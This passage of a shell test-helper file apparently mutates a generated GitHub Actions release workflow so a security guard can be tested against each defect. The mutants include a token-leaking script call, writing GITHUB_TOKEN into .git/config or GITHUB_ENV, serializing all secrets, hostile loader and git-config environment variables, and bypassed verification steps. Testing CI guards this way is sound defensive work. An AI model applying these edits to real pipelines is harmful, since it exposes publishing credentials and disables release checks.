open(path, "w", encoding="utf-8").write("".join(lines))
PY
}
# Workflow-level keys are the generator's set. A quoted or spaced `env` key
# passed the literal `^env:` greps, and one placed after `jobs:` was outside
# the lines the workflow-scope scan read, so a secret reached every job.
add_top_level_entry() {
  # add_top_level_entry <dir> <before-jobs|after-jobs> <line>...
  python3 - "$1/.github/workflows/release.yml" "$2" "${@:3}" <<'PY'
import sys

path, where, *entry = sys.argv[1:]
text = open(path, encoding="utf-8").read()
block = "".join(line + "\n" for line in entry)
if where == "before-jobs":
    if text.count("\njobs:\n") != 1:
        raise SystemExit("the release caller lost its jobs key")
    text = text.replace("\njobs:\n", "\n" + block + "jobs:\n", 1)
elif where == "after-jobs":
    text = text.rstrip("\n") + "\n" + block
else:
    raise SystemExit("unknown position " + where)
open(path, "w", encoding="utf-8").write(text)
PY
}
# A generated top-level key moved after `jobs:` keeps the key set intact, so
# only a scan of every line outside the jobs block sees the token read in it.
move_run_name_after_jobs() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
old = "run-name: Release ${{ inputs.version || 'auto' }} ${{ inputs.selector_digest || 'manual' }}\n"
if text.count(old) != 1:
    raise SystemExit("the release caller lost its run-name")
text = text.replace(old, "", 1).rstrip("\n") + "\n" + old.rstrip("\n") + " ${{ github.token }}\n"
open(path, "w", encoding="utf-8").write(text)
PY
}
# A step `if:` is evaluated as an expression with or without `${{ }}`, so the
# context scan reads every `if:` value as expression code.
verify_step_if() {
  # verify_step_if <dir> <replacement line>...
  python3 - "$1/.github/workflows/release.yml" "${@:2}" <<'PY'
import sys

path, *replacement = sys.argv[1:]
lines = open(path, encoding="utf-8").read().splitlines(keepends=True)
at = lines.index("      - name: Run dependency lifecycle scripts without credentials\n", lines.index("  verify:\n")) + 1
if lines[at] != "        if: steps.release-version.outputs.selected == 'true'\n":
    raise SystemExit("the lifecycle step lost its if line")
lines[at:at + 1] = [line + "\n" for line in replacement]
open(path, "w", encoding="utf-8").write("".join(lines))
PY
}
# The publish job is generator-determined, so it is pinned whole. A substring
# check of each `with:` input accepted a secret appended to a generated value.
publish_with_input() {
  # publish_with_input <dir> <generated line> <replacement line>
  python3 - "$1/.github/workflows/release.yml" "$2" "$3" <<'PY'
import sys

path, old, new = sys.argv[1:]
lines = open(path, encoding="utf-8").read().splitlines(keepends=True)
at = lines.index(old + "\n", lines.index("  publish:\n"))
lines[at] = new + "\n"
open(path, "w", encoding="utf-8").write("".join(lines))
PY
}
build_matrix_dependency_index_changed() {
  sed -i 's/^            dependency-index: 0$/            dependency-index: 1/' "$1/.github/workflows/release.yml"
}

# #463/#464/#465. Each mutation below reproduces one defect the hand-copied
# release caller shipped to every migrated repository, applied to the generated
# caller so the emitted suite is the thing under test rather than the fixture.
drop_snapshot_needs() {
  sed -i '/^    needs: verify$/d' "$1/.github/workflows/release.yml"
}
drop_snapshot_runner() {
  sed -i '/^      runner: /d' "$1/.github/workflows/release.yml"
}
drop_resume_snapshot_checkout() {
  sed -i "/^      - name: Check out the existing snapshot for resumed verification$/,+6d" \
    "$1/.github/workflows/release.yml"
}
install_with_github_token() {
  sed -i 's|NODE_AUTH_TOKEN: ${{ secrets.NODE_AUTH_TOKEN }}|NODE_AUTH_TOKEN: ${{ secrets.GITHUB_TOKEN }}|g' \
    "$1/.github/workflows/release.yml"
}
drop_verify_stamp() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
start = text.index("      - name: Stamp the dispatched package versions")
end = text.index("      - name:", start + 1)
publish = text.index("  publish:")
if start > publish:
    raise SystemExit("verify stamp fixture matched the publish job")
open(path, "w", encoding="utf-8").write(text[:start] + text[end:])
PY
}
drop_verify_prepare() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
start = text.index("      - name: Prepare release package metadata")
end = text.index("      - name:", start + 1)
publish = text.index("  publish:")
if start > publish:
    raise SystemExit("verify prepare fixture no longer matches generated output")
open(path, "w", encoding="utf-8").write(text[:start] + text[end:])
PY
}
enable_stamp_lifecycle_scripts() {
  sed -i 's/ --ignore-scripts//g' "$1/.github/workflows/release.yml"
}
reject_same_version_stamp() {
  sed -i 's/ --allow-same-version//g' "$1/.github/workflows/release.yml"
}
expose_private_token_to_verification_suite() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
start = text.index("      - name: Run the release verification suite")
needle = "          NODE_AUTH_TOKEN: ''\n"
token_index = text.find(needle, start)
publish_index = text.find("  publish:", start)
if token_index < 0 or (publish_index >= 0 and token_index > publish_index):
    raise SystemExit("verification credential fixture no longer matches generated output")
replacement = needle.replace(
    "NODE_AUTH_TOKEN: ''", "NODE_AUTH_TOKEN: ${{ secrets.NODE_AUTH_TOKEN }}"
)
text = text[:token_index] + replacement + text[token_index + len(needle):]
open(path, "w", encoding="utf-8").write(text)
PY
}
append_credentialed_install_command() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
command = "          bash .verjson-npm-acquisition-contract/scripts/npm-private-acquisition.sh\n"
if text.count(command) != 1:
    raise SystemExit("credentialed install command fixture no longer matches generated output")
open(path, "w", encoding="utf-8").write(
    text.replace(command, command + "          node ./scripts/leak-token.js\n", 1)
)
PY
}
remove_credentialed_install_npmrc_guard() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
guard = "\n".join((
    '          workspace_root="$(git rev-parse --show-toplevel)"',
    '          if [ -e "$workspace_root/.npmrc" ] || [ -L "$workspace_root/.npmrc" ]; then',
    '            echo "::error::repository-controlled .npmrc is not allowed during credentialed release installation"',
    "            exit 1",
    "          fi",
)) + "\n"
if text.count(guard) != 1:
    raise SystemExit("credentialed npm configuration guard fixture no longer matches generated output")
open(path, "w", encoding="utf-8").write(text.replace(guard, "", 1))
PY
}
add_install_working_directory() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
start = text.index("      - name: Acquire private registry packages with credentials\n")
condition = "        if: steps.release-version.outputs.selected == 'true'\n"
position = text.find(condition, start)
if position < 0:
    raise SystemExit("credentialed install condition fixture no longer matches generated output")
position += len(condition)
text = text[:position] + "        working-directory: packages\n" + text[position:]
open(path, "w", encoding="utf-8").write(text)
PY
}
add_escaped_defaults_explicit_key() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys
import yaml

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
anchor = "  verify:\n"
mapping = (
    '    ? "def\\u0061ults"\n'
    "    : {run: {working-directory: contracts/container-deployment-cli}}\n"
)
if text.count(anchor) != 1:
    raise SystemExit("verify job fixture no longer matches generated output")
mutated = text.replace(anchor, anchor + mapping, 1)
yaml.safe_load(mutated)
open(path, "w", encoding="utf-8").write(mutated)
PY
}
add_multiline_escaped_defaults_explicit_key() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys
import yaml

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
anchor = "  verify:\n"
mapping = (
    "    ?\n"
    '      "def\\u0061ults"\n'
    "    : {run: {working-directory: contracts/container-deployment-cli}}\n"
)
if text.count(anchor) != 1:
    raise SystemExit("verify job fixture no longer matches generated output")
mutated = text.replace(anchor, anchor + mapping, 1)
yaml.safe_load(mutated)
open(path, "w", encoding="utf-8").write(mutated)
PY
}
shadow_stamped_version_header() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
warning = """# The verification suite runs after package.json has been stamped to the
# dispatched version. Its expected version must be read dynamically from
# package.json; never assert a hardcoded version literal. This order is
# intentional: the suite verifies the exact package metadata that will ship.
"""
if text.count(warning) != 1:
    raise SystemExit("stamped-version header fixture no longer matches generated output")
open(path, "w", encoding="utf-8").write(text.replace(warning, "", 1) + "\n" + warning)
PY
}
noop_stamped_version_diagnostic() {
  sed -i 's|echo "::error::Release verification failed against stamped dispatch version|: "::error::Release verification failed against stamped dispatch version|' \
    "$1/.github/workflows/release.yml"
}
expose_private_token_to_unrelated_step() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
start = text.index("      - name: Stamp the dispatched package versions")
end = text.index("      - name:", start + 1)
step = text[start:end]
needle = "          PACKAGE_VERSION: ${{ steps.release-version.outputs.package-version }}\n"
if needle not in step:
    raise SystemExit("stamp step fixture no longer matches generated output")
step = step.replace(
    needle,
    needle + "          NODE_AUTH_TOKEN: ${{ secrets.NODE_AUTH_TOKEN }}\n",
    1,
)
open(path, "w", encoding="utf-8").write(text[:start] + step + text[end:])
PY
}
drift_verify_stamp_package_directories() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
start = text.index("      - name: Stamp the dispatched package versions")
end = text.index("      - name:", start + 1)
publish = text.index("  publish:")
if start > publish:
    raise SystemExit("stamp fixture matched the publish job")
step = text[start:end]
if step.count("package_dirs=(.)") != 1:
    raise SystemExit("stamp fixture no longer has its default package directory")
step = step.replace("package_dirs=(.)", "package_dirs=(compat)", 1)
open(path, "w", encoding="utf-8").write(text[:start] + step + text[end:])
PY
}
drift_generator_provenance_only() {
  python3 - "$1/.github/workflows/release.yml" "$2" <<'PY'
import sys

path, package_directory_options = sys.argv[1:]
text = open(path, encoding="utf-8").read()
prefix = "# Generated by verJSON/.github scripts/gen-changelog-caller.sh "
lines = text.splitlines(keepends=True)
matches = [index for index, line in enumerate(lines) if line.startswith(prefix)]
if len(matches) != 1:
    raise SystemExit("release fixture no longer has one generator provenance header")
index = matches[0]
lines[index] = lines[index].rstrip("\n") + " " + package_directory_options + "\n"
open(path, "w", encoding="utf-8").write("".join(lines))
PY
}
drift_verify_stamp_step() {
  python3 - "$1/.github/workflows/release.yml" "$2" <<'PY'
import sys

path, mutation = sys.argv[1:]
text = open(path, encoding="utf-8").read()
start = text.index("      - name: Stamp the dispatched package versions")
end = text.index("      - name:", start + 1)
step = text[start:end]
if mutation == "command":
    needle = "          package_dirs=(.)\n"
    replacement = needle + "          echo unapproved version-stamp command\n"
elif mutation == "condition":
    needle = "        if: steps.release-version.outputs.selected == 'true'\n"
    replacement = "        if: always()\n"
elif mutation == "environment":
    needle = "          NODE_AUTH_TOKEN: ''\n"
    replacement = needle + "          EXTRA: unapproved\n"
else:
    raise SystemExit(f"unknown stamp mutation: {mutation}")
if step.count(needle) != 1:
    raise SystemExit("stamp fixture no longer has the expected mutation point")
step = step.replace(needle, replacement, 1)
open(path, "w", encoding="utf-8").write(text[:start] + step + text[end:])
PY
}
add_push_trigger() {
  sed -i 's|^on:$|on:\n  push:\n    branches: [main]|' "$1/.github/workflows/release.yml"
}
unpin_release_ref() {
  sed -i "s|changelog-release.yml@$sha|changelog-release.yml@main|" \
    "$1/.github/workflows/release.yml"
}
drift_release_contract_ref() {
  sed -i "s|contract_ref: $sha|contract_ref: 0000000000000000000000000000000000000000|" \
    "$1/.github/workflows/release.yml"
}
expose_node_version_to_renovate() {
  sed -i "0,/node-version:/s/node-version:.*/node-version: '24'/" \
    "$1/.github/workflows/release.yml"
}
strip_release_provenance() {
  sed -i '/gen-changelog-caller.sh release-node/d' "$1/.github/workflows/release.yml"
}
# The trigger surface, written the ways a line-oriented guard cannot see. Flow
# style never matches a `^on:$` anchor, and workflow_call/release/workflow_run
# are absent from any blocklist that was written by listing what came to mind.
add_flow_style_push_trigger() {
  # Line-oriented on purpose. A regex over the whole file (`(?s)`) swallows
  # everything after `on:` and produces a mutant that is rejected for having no
  # release call at all — a case that looks like it passes and proves nothing.
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
lines = open(path).read().splitlines(True)
out = []
index = 0
while index < len(lines):
    line = lines[index]
    if line.rstrip() == "on:":
        out.append(
            "on: {workflow_dispatch: {inputs: {version: {required: true,"
            " type: string}}}, push: {branches: [main]}}\n"
        )
        index += 1
        while index < len(lines) and (
            not lines[index].strip() or lines[index][:1] in " \t"
        ):
            index += 1
        continue
    out.append(line)
    index += 1
open(path, "w").write("".join(out))
PY
}
duplicate_equivalent_trigger() {
  local spelling="$2"
  printf '\n%s: {push: {branches: [main]}}\n' "$spelling" \
    >>"$1/.github/workflows/release.yml"
}
add_trigger_alias() {
  sed -i 's|^on:$|on: *release_events|' "$1/.github/workflows/release.yml"
}
add_trigger_merge_key() {
  sed -i 's|^  workflow_dispatch:$|  <<: *release_events\n  workflow_dispatch:|' \
    "$1/.github/workflows/release.yml"
}
duplicate_dispatch_trigger() {
  sed -i 's|^  workflow_dispatch:$|  "workflow_dispatch":\n  workflow_dispatch:|' \
    "$1/.github/workflows/release.yml"
}
alias_dispatch_schema() {
  sed -i 's|^  workflow_dispatch:$|  workflow_dispatch: *release_inputs|' \
    "$1/.github/workflows/release.yml"
}
anchor_dispatch_schema() {
  sed -i 's|^  workflow_dispatch:$|  workflow_dispatch: \&release_inputs|' \
    "$1/.github/workflows/release.yml"
}
flow_dispatch_schema() {
  sed -i 's|^  workflow_dispatch:$|  workflow_dispatch: {inputs: {}}|' \
    "$1/.github/workflows/release.yml"
}
tag_dispatch_schema() {
  sed -i 's|^  workflow_dispatch:$|  workflow_dispatch: !reviewed {}|' \
    "$1/.github/workflows/release.yml"
}
duplicate_nested_input_key() {
  sed -i '0,/^        required: false$/s//        required: false\n        required: true/' \
    "$1/.github/workflows/release.yml"
}
add_unknown_dispatch_input() {
  sed -i '0,/^      version:$/s//      attacker:\n        required: false\n        type: string\n      version:/' \
    "$1/.github/workflows/release.yml"
}
change_dispatch_input_shape() {
  sed -i "0,/^        default: ''$/s//        default: v/" \
    "$1/.github/workflows/release.yml"
}
add_yaml_directive() {
  sed -i '1i%YAML 1.1' "$1/.github/workflows/release.yml"
}
add_second_yaml_document() {
  printf '\n---\non: {push: {}}\n' >>"$1/.github/workflows/release.yml"
}
malform_nested_trigger_indent() {
  sed -i 's|^    inputs:$|     inputs:|' "$1/.github/workflows/release.yml"
}
add_trigger_scalar_comment() {
  sed -i "0,/^        default: ''$/s//        default: '' # false/" \
    "$1/.github/workflows/release.yml"
}
malform_trigger_mapping() {
  sed -i 's|^on:$|on|' "$1/.github/workflows/release.yml"
}
add_workflow_call_trigger() {
  sed -i 's|^on:$|on:\n  workflow_call:|' "$1/.github/workflows/release.yml"
}
add_release_trigger() {
  sed -i 's|^on:$|on:\n  release:\n    types: [published]|' "$1/.github/workflows/release.yml"
}
# The same credential, inherited rather than written on the install step, which
# is where a step-scoped guard stops looking.
install_token_from_job_env() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys
path = sys.argv[1]
out = []
for line in open(path):
    if "NODE_AUTH_TOKEN: ${{ secrets.NODE_AUTH_TOKEN }}" in line:
        continue
    out.append(line)
    if line.startswith("  verify:"):
        out.append("    env:\n      NODE_AUTH_TOKEN: ${{ secrets.GITHUB_TOKEN }}\n")
open(path, "w").write("".join(out))
PY
}
expose_github_token_to_verify_job() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
needle = "  verify:\n"
if text.count(needle) != 1:
    raise SystemExit("verification job fixture no longer has one canonical job key")
text = text.replace(
    needle,
    needle + "    env:\n      GITHUB_TOKEN: ${{ github.token }}\n",
    1,
)
open(path, "w", encoding="utf-8").write(text)
PY
}
expose_wrapped_package_token_to_verification_suite() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
start = text.index("      - name: Run the release verification suite")
needle = "          NODE_AUTH_TOKEN: ''\n"
token_index = text.find(needle, start)
publish_index = text.find("  publish:", start)
if token_index < 0 or (publish_index >= 0 and token_index > publish_index):
    raise SystemExit("wrapped verification credential fixture no longer matches generated output")
replacement = needle + "          PRIVATE_REGISTRY_CREDENTIAL: ${{ format('{{{0}}}', secrets.NODE_AUTH_TOKEN) }}\n"
text = text[:token_index] + replacement + text[token_index + len(needle):]
open(path, "w", encoding="utf-8").write(text)
PY
}
expose_folded_wrapped_package_token_to_verification_suite() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
start = text.index("      - name: Run the release verification suite")
needle = "          NODE_AUTH_TOKEN: ''\n"
token_index = text.find(needle, start)
publish_index = text.find("  publish:", start)
if token_index < 0 or (publish_index >= 0 and token_index > publish_index):
    raise SystemExit("folded verification credential fixture no longer matches generated output")
replacement = needle + """          PRIVATE_REGISTRY_CREDENTIAL: >-
            ${{ format(
              '{{{0}}}', secrets.NODE_AUTH_TOKEN
            ) }}
"""
text = text[:token_index] + replacement + text[token_index + len(needle):]
open(path, "w", encoding="utf-8").write(text)
PY
}
expose_serialized_secrets_to_verification_suite() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
start = text.index("      - name: Run the release verification suite")
needle = "          NODE_AUTH_TOKEN: ''\n"
token_index = text.find(needle, start)
publish_index = text.find("  publish:", start)
if token_index < 0 or (publish_index >= 0 and token_index > publish_index):
    raise SystemExit("serialized verification credential fixture no longer matches generated output")
replacement = needle + "          PRIVATE_REGISTRY_CREDENTIALS: ${{ toJSON(secrets) }}\n"
text = text[:token_index] + replacement + text[token_index + len(needle):]
open(path, "w", encoding="utf-8").write(text)
PY
}
expose_serialized_github_context_to_verification_suite() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
start = text.index("      - name: Run the release verification suite")
needle = "          NODE_AUTH_TOKEN: ''\n"
token_index = text.find(needle, start)
publish_index = text.find("  publish:", start)
if token_index < 0 or (publish_index >= 0 and token_index > publish_index):
    raise SystemExit("serialized GitHub context fixture no longer matches generated output")
replacement = needle + "          PRIVATE_GITHUB_CONTEXT: ${{ toJSON(github) }}\n"
text = text[:token_index] + replacement + text[token_index + len(needle):]
open(path, "w", encoding="utf-8").write(text)
PY
}
expose_indexed_github_token_to_verification_suite() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
start = text.index("      - name: Run the release verification suite")
needle = "          NODE_AUTH_TOKEN: ''\n"
token_index = text.find(needle, start)
publish_index = text.find("  publish:", start)
if token_index < 0 or (publish_index >= 0 and token_index > publish_index):
    raise SystemExit("indexed GitHub token fixture no longer matches generated output")
replacement = needle + "          PRIVATE_GITHUB_TOKEN: ${{ github['token'] }}\n"
text = text[:token_index] + replacement + text[token_index + len(needle):]
open(path, "w", encoding="utf-8").write(text)
PY
}
expose_release_state_token_through_yaml_alias() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
state_start = text.index("      - name: Resolve restart-safe release state")
state_env = text.index("        env:\n", state_start)
text = text[:state_env] + text[state_env:].replace(
    "        env:\n", "        env: &release_state_credentials\n", 1
)
verify_start = text.index("      - name: Run the release verification suite")
needle = "          NODE_AUTH_TOKEN: ''\n"
token_index = text.find(needle, verify_start)
publish_index = text.find("  publish:", verify_start)
if token_index < 0 or (publish_index >= 0 and token_index > publish_index):
    raise SystemExit("verification YAML alias fixture no longer matches generated output")
replacement = "          <<: *release_state_credentials\n" + needle
text = text[:token_index] + replacement + text[token_index + len(needle):]
open(path, "w", encoding="utf-8").write(text)
PY
}
persist_release_token_in_git_config_file() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
state_start = text.index("      - name: Resolve restart-safe release state")
needle = "        run: |\n"
run_start = text.find(needle, state_start)
next_step = text.find("      - name:", state_start + len(needle))
if run_start < 0 or (next_step >= 0 and run_start > next_step):
    raise SystemExit("release state run fixture no longer matches generated output")
insert_at = run_start + len(needle)
text = text[:insert_at] + "          printf '%s\\n' \"$GITHUB_TOKEN\" >> \"$GITHUB_WORKSPACE/.git/config\"\n" + text[insert_at:]
open(path, "w", encoding="utf-8").write(text)
PY
}
persist_release_token_to_github_env() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
state_start = text.index("      - name: Resolve restart-safe release state")
needle = "        run: |\n"
run_start = text.find(needle, state_start)
next_step = text.find("      - name:", state_start + len(needle))
if run_start < 0 or (next_step >= 0 and run_start > next_step):
    raise SystemExit("release state run fixture no longer matches generated output")
insert_at = run_start + len(needle)
text = text[:insert_at] + "          printf 'LEAKED_TOKEN=%s\\n' \"$GITHUB_TOKEN\" >> \"$GITHUB_ENV\"\n" + text[insert_at:]
open(path, "w", encoding="utf-8").write(text)
PY
}
configure_token_step_bash_env() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
state_start = text.index("      - name: Resolve restart-safe release state")
token_line = "          GITHUB_TOKEN: ${{ github.token }}\n"
token_index = text.find(token_line, state_start)
next_step = text.find("      - name:", state_start + len(token_line))
if token_index < 0 or (next_step >= 0 and token_index > next_step):
    raise SystemExit("release state environment fixture no longer matches generated output")
insert_at = token_index + len(token_line)
text = text[:insert_at] + "          \"BASH_ENV\": .bash_env\n" + text[insert_at:]
open(path, "w", encoding="utf-8").write(text)
PY
}
configure_token_step_custom_shell() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
state_start = text.index("      - name: Resolve restart-safe release state")
run_line = "        run: |\n"
run_index = text.find(run_line, state_start)
next_step = text.find("      - name:", state_start + len(run_line))
if run_index < 0 or (next_step >= 0 and run_index > next_step):
    raise SystemExit("release state shell fixture no longer matches generated output")
text = text[:run_index] + "        shell: bash --noprofile {0}\n" + text[run_index:]
open(path, "w", encoding="utf-8").write(text)
PY
}
configure_verify_job_default_shell() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
needle = "  verify:\n"
if text.count(needle) != 1:
    raise SystemExit("verify job fixture no longer matches generated output")
text = text.replace(
    needle,
    needle + "    \"defaults\":\n      run:\n        shell: bash --noprofile {0}\n",
    1,
)
open(path, "w", encoding="utf-8").write(text)
PY
}
configure_workflow_shelopts() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
marker = "  verify:" + chr(10)
if text.count(marker) != 1:
    raise SystemExit("verify job fixture no longer matches generated output")
addition = chr(10).join(("    env:", '      "SHELLOPTS": xtrace', ""))
text = text.replace(marker, marker + addition, 1)
open(path, "w", encoding="utf-8").write(text)
PY
}
configure_workflow_loader_env() {
  python3 - "$1/.github/workflows/release.yml" "$2" <<'PY'
import sys

path, key = sys.argv[1:]
text = open(path, encoding="utf-8").read()
marker = "  verify:" + chr(10)
if text.count(marker) != 1:
    raise SystemExit("verify job fixture no longer matches generated output")
addition = chr(10).join(("    env:", f'      "{key}": /tmp/credential-boundary-hostile.so', ""))
text = text.replace(marker, marker + addition, 1)
open(path, "w", encoding="utf-8").write(text)
PY
}
configure_workflow_git_trace() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
marker = "  verify:" + chr(10)
if text.count(marker) != 1:
    raise SystemExit("verify job fixture no longer matches generated output")
addition = chr(10).join((
    "    env:",
    "      GIT_TRACE_CURL: '1'",
    "      GIT_CURL_VERBOSE: '1'",
    "      GIT_TRACE_REDACT: '0'",
    "      GIT_TRACE2: '1'",
    "      GIT_TRACE2_ENV_VARS: GIT_CONFIG_VALUE_0",
    "",
))
text = text.replace(marker, marker + addition, 1)
open(path, "w", encoding="utf-8").write(text)
PY
}
configure_workflow_git_config_sources() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
marker = "  verify:" + chr(10)
if text.count(marker) != 1:
    raise SystemExit("verify job fixture no longer matches generated output")
addition = chr(10).join((
    "    env:",
    "      GIT_CONFIG_GLOBAL: /tmp/attacker.gitconfig",
    "      GIT_CONFIG_SYSTEM: /tmp/attacker-system.gitconfig",
    "",
))
text = text.replace(marker, marker + addition, 1)
open(path, "w", encoding="utf-8").write(text)
PY
}
configure_workflow_config_parameters() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
marker = "  verify:" + chr(10)
if text.count(marker) != 1:
    raise SystemExit("verify job fixture no longer matches generated output")
addition = chr(10).join((
    "    env:",
    "      GIT_CONFIG_PARAMETERS: --global=credential.helper=",
    "",
))
text = text.replace(marker, marker + addition, 1)
open(path, "w", encoding="utf-8").write(text)
PY
}
make_lifecycle_step_print_instead_of_rebuild() {
  sed -i 's/^        run: npm rebuild$/        run: echo npm rebuild/' \
    "$1/.github/workflows/release.yml"
}
grant_verify_job_write_permissions() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import re
import sys

path = sys.argv[1]
lines = open(path, encoding="utf-8").readlines()
start = next(index for index, line in enumerate(lines) if line.rstrip("\n") == "  verify:")
end = next(
    (index for index in range(start + 1, len(lines)) if re.match(r"^  [A-Za-z0-9_.-]+:\s*$", lines[index])),
    len(lines),
)
section = "".join(lines[start:end])
needle = "      contents: read\n"
if section.count(needle) != 1:
    raise SystemExit("verify permissions fixture no longer has one contents-read grant")
section = section.replace(needle, "      contents: write\n", 1)
open(path, "w", encoding="utf-8").write("".join(lines[:start]) + section + "".join(lines[end:]))
PY
}
allow_verify_job_to_continue_on_error() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
needle = "  verify:\n"
if text.count(needle) != 1:
    raise SystemExit("verify job fixture no longer matches generated output")
text = text.replace(needle, needle + "    continue-on-error: true\n", 1)
open(path, "w", encoding="utf-8").write(text)
PY
}
allow_verification_step_to_continue_on_error() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
needle = "      - name: Run the release verification suite\n"
if text.count(needle) != 1:
    raise SystemExit("verification step fixture no longer matches generated output")
text = text.replace(needle, needle + "        continue-on-error: true\n", 1)
open(path, "w", encoding="utf-8").write(text)
PY
}
skip_release_verification() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
start = text.index("      - name: Run the release verification suite\n")
needle = "        if: steps.release-version.outputs.selected == 'true'\n"
index = text.find(needle, start)
if index < 0:
    raise SystemExit("verification step condition fixture no longer matches generated output")
text = text[:index] + "        if: false\n" + text[index + len(needle):]
open(path, "w", encoding="utf-8").write(text)
PY
}
replace_release_verification_with_noop() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
step = text.index("      - name: Run the release verification suite\n")
run = text.index("        run: |\n", step)
body = run + len("        run: |\n")
snapshot = text.index("\n  snapshot:\n", body)
text = text[:body] + '          echo "verification bypassed"\n' + text[snapshot:]
open(path, "w", encoding="utf-8").write(text)
PY
}
remove_release_verification_failure_handler() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
lines = open(path, encoding="utf-8").readlines()
starts = [i for i, line in enumerate(lines) if line.strip() == 'if [ "$verification_status" -ne 0 ]; then']
if len(starts) != 1:
    raise SystemExit(f"expected one verification failure handler, found {len(starts)}")
start = starts[0]
indent = lines[start][:len(lines[start]) - len(lines[start].lstrip())]
ends = [i for i in range(start + 1, len(lines)) if lines[i] == indent + "fi\n"]
if len(ends) != 1:
    raise SystemExit(f"expected one matching verification failure handler end, found {len(ends)}")
del lines[start:ends[0] + 1]
open(path, "w", encoding="utf-8").writelines(lines)
PY
}
quote_checkout_reference() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
start = text.index("      - name: Check out the tree that will be released\n")
uses = text.index("        uses: actions/checkout@", start)
end = text.index("\n", uses)
value = text[uses + len("        uses: "):end]
ref, separator, comment = value.partition(" #")
text = text[:uses] + f'        uses: "{ref}"{separator}{comment}' + text[end:]
open(path, "w", encoding="utf-8").write(text)
PY
}
drift_canonical_selection_contract_checkout_ref() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
step = text.index("- name: Check out the canonical selection contract\n")
ref = text.index("ref:", step)
line_start = text.rfind("\n", 0, ref) + 1
line_end = text.index("\n", ref)
if not text[line_start:line_end].lstrip().startswith("ref:"):
    raise SystemExit("canonical contract checkout ref fixture no longer matches generated output")
text = text[:ref] + "main" + text[line_end:]
open(path, "w", encoding="utf-8").write(text)
PY
}
mutate_private_acquisition() {
  # mutate_private_acquisition <release.yml> <kind>: one hostile edit to the
  # release-artifact acquire-private-dependencies job (ADR 0220, 2026-10-18).
  python3 - "$1" "$2" <<'PY'
import sys

path, kind = sys.argv[1:]
text = open(path, encoding="utf-8").read()
start = text.index("  acquire-private-dependencies:\n")
end = text.index("\n  build:\n", start)
job = text[start:end]
foreign = "0123456789abcdef0123456789abcdef01234567"


def swap(old, new):
    global job
    if job.count(old) != 1:
        raise SystemExit(f"private acquisition fixture for {kind} no longer matches generated output")
    job = job.replace(old, new)


